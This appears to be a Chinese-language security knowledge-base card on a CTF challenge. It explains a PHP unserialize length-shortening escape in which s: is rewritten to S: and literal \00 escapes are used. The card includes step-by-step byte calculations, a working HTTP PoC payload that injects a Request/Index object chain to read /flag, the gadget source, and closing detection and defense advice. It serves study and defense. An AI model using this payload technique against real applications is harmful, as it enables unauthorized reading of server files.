---
id: web-php-deserialization-s-hex-null-shortening-location-escape
title: PHP 反序列化 S 十六进制 \00 缩短长度逃逸：preg_replace 把 s 换成 S 后改写 Location 注入 __toString→__get 读文件
type: scenario
domain: web
path: web/php/deserialization
technique: php-unserialize-capital-s-null-escape-length-shortening
tags:
- php
- deserialization
- character-escape
- s-hex
- length-mismatch
- preg-replace
- tostring
- get
- file-read
- ctf
cve: []
severity: high
confidence: high
status: verified
created: '2026-11-17'
updated: '2026-11-17'
verification:
  verified_by: verifier-V895
  verified_at: '2026-11-17T08:23:26+08:00'
  notes: 已对照原文与 19 张图逐项核对：图16/12 确认 Service 代码为 serialize($this->post) 后 santi($serialize_data) 再 unserialize(preg_replace('/s:/','S:',$serialize_data))，与卡一致；图13/14 确认 __toString 返回 $this->hhhhh->b、Index::__get 返回 file_get_contents('/flag')；图17/18 本地序列化 s:46 与吞并前缀计算、图19 提交字面 11 个 \00 后成功回显 flag，均与卡一致。核对时修正：利用步骤 S:4 更正为 S:33（图19 实测 s:33）；PoC 的 Location 值补齐第三个闭合 }；删除“\00 以 %00 发送”的错误说法，改为必须发送字面反斜杠 0 0（%00 会变成真实空字节导致失效）。未复跑；原文未给受影响版本。
url: /docs/web/php/deserialization/web-php-deserialization-s-hex-null-shortening-location-escape/
draft: false
kb_aliases:
- S 类型十六进制转义
- 反序列化字符串逃逸
- preg_replace s 换 S
- \00 缩短长度
- Location 字段逃逸
- __toString __get 文件读取
---

## 一句话结论

应用先 `serialize($post)`、经 `santi()` 检查后 `preg_replace('/s:/','S:', ...)` 再 `unserialize`，序列化串被整体改成大写 `S` 类型；`S` 字符串支持 `\xx` 十六进制转义，每写一个 `\00` 源码占 3 字符而解码后只算 1 字节，声明长度不变、实际消耗变短，攻击者用若干个 `\00` 吞掉结构前缀，使另一可控字段 `Location` 被重新解析为对象，接上 `__toString`→`__get`→`file_get_contents('/flag')` 读取文件。

## 原理

- PHP 序列化中小写 `s:<len>:"..."` 是普通字符串，大写 `S:<len>:"..."` 支持 `\xx` 十六进制转义，长度按解码后的字节数计算。
- 本题 MVC 的 Service 对 POST 数组 `serialize()`，`santi()` 校验序列化串中不含单引号，随后 `preg_replace('/s:/', 'S:', $serialize_data)` 把**所有**小写 `s:` 替换为大写 `S:`，再交给 `unserialize()`。替换本身不影响长度，但把普通字符串全部变成可写十六进制转义的 `S` 字符串。
- `S` 字符串里 `\00` 在源码中占 3 个字符，解码后只代表 1 个空字节；解析器按转义后的字节推进，源码剩余消费量比声明长度多 2 字节/个。攻击者在可控字段 `a` 中放入 N 个 `\00`，就能让该字段“吞掉”后续 N×2 字节的结构前缀（如 `";s:8:"Location";s:63:`），使原本作为 `Location` 字符串值的部分错位成新的键值对。
- `Location` 的值以 `;s:8:"Location";O:7:"Request":...` 开头，错位后解析器把它当成新的 `Location` 键，值为攻击者构造的 `Request` 对象；对象内 `hhhhh` 指向 `Index` 对象。
- 漏洞后半段是 POP 链：`user_view($data['Location'])` 中 `echo "Hello,".$this->return_string` 触发 `Request::__toString()`；`__toString` 访问 `$this->hhhhh->b`，`b` 是 `Index` 上不存在的属性，触发 `Index::__get()`，其中 `return file_get_contents('/flag')` 读取文件并随 echo 回显。

## 触发条件

- 应用对用户输入 `serialize()` 后经过会把 `s:` 改成 `S:` 的替换（或直接允许用户提交 `S` 类型字符串），再 `unserialize()`。
- 序列化串中存在至少一个攻击者可控制内容的字段（本例 `a`），且其前方/后方结构可被精确计算长度。
- 存在可利用的魔术方法链：`__toString` 触发属性访问，`__get` 中调用 `file_get_contents`（或其它敏感 sink）。
- 攻击者能本地复刻 `serialize()` 与替换结果，逐字节配平需要吞掉的结构长度。

## 利用步骤

1. 本地按题目 POST 结构序列化，记录 `a` 与 `Location` 字段前后缀的字节数；确认目标要把 `Location` 从字符串改写为对象。
2. 计算需要吞掉的前缀长度：本例 `";s:8:"Location";s:63:` 共 22 字节；每个 `\00` 缩短 2 字节，因此需要 11 个 `\00`。
3. POST 时让 `a` 的值只含 11 个 `\00`（以字面反斜杠+两个 0 文本发送），`Location` 的值设为 `;s:8:"Location";O:7:"Request":1:{s:5:"hhhhh";O:5:"Index":0:{}}}`。
4. 服务端 `preg_replace` 把 `s:` 全部改为 `S:`，本例序列化出的 `s:33:"\00...\00"`（11 个 `\00` 共 33 字符）变为 `S:33:"\00...\00"`，反序列化时按解码后长度吞掉 22 字节结构前缀，`Location` 被解析为 `Request` 对象。
5. 进入 `user_view` 后 `echo` 触发 `Request::__toString`→`Index::__get`→`file_get_contents('/flag')`，页面回显 flag。

## PoC

```http
POST /Service HTTP/1.1
Content-Type: application/x-www-form-urlencoded

a=\00\00\00\00\00\00\00\00\00\00\00&Location=;s:8:"Location";O:7:"Request":1:{s:5:"hhhhh";O:5:"Index":0:{}}}
```

（`\00` 必须以反斜杠+两个 0 的**字面文本**发送，不能 URL 编码成 `%00`：编码后服务端收到真实空字节，`serialize()` 得到 `s:11:"<11 个 NUL>"`，`S` 解析时无转义可缩短，逃逸即失效。原文用 Burp 直接提交字面 `\00`，共 11 个。）

关键 gadget 源码：

```php
class Request {
    public $hhhhh;
    public function __toString(){ return $this->hhhhh->b; }   // 访问不存在的 b -> Index::__get
}
class Index {
    public function __get($name){ return file_get_contents('/flag'); }
}
```

## 变体与关联

- 变体：只要应用存在 `preg_replace('/s:/','S:',...)` 或等价地把字符串统一改成 `S` 类型，任何 `\xx` 转义都能造成按 2 字节/个的缩短，可用于吞并任意结构前缀。
- 变体：反方向（字符变多）可用 `x→yy`、`php→yy` 等替换；字符变少可用关键字删除或长换短，但本卡是“同文本替换后利用 S 转义语义”造成的变短，与 `str_replace` 长度差不同。
- 关联：[[web-php-deserialization-capital-s-hex-escape-regex-filter-bypass]]（同为 `S` 类型但用于绕过小写正则，无长度操纵）、[[web-php-deserialization-session-s-hex-escape-admin-forge]]（S 转义伪造 admin）、[[web-php-deserialization-str-replace-length-shortening-escape]]（str_replace 变短逃逸）、[[web-php-deserialization-easy-serialize-php-key-name-value-escape]]（删除关键字变短逃逸）。

## 检测与防御

- 检测：请求体出现 `S:`、`\00`/`\xx` 转义且数量与序列化结构前缀长度相关；序列化串声明长度与实际消耗不一致；`unserialize` 前存在 `preg_replace` 把 `s:` 改 `S:` 的代码。
- 防御：不要对序列化文本做改变类型/长度的正则替换；先反序列化到受限结构再校验；使用 `unserialize($data, ['allowed_classes' => [...]])` 白名单，或改用 JSON。
- 加固：移除 `__toString`/`__get` 中的文件读取与敏感操作；对进入 sink 的路径做白名单校验；禁止不可信数据反序列化。
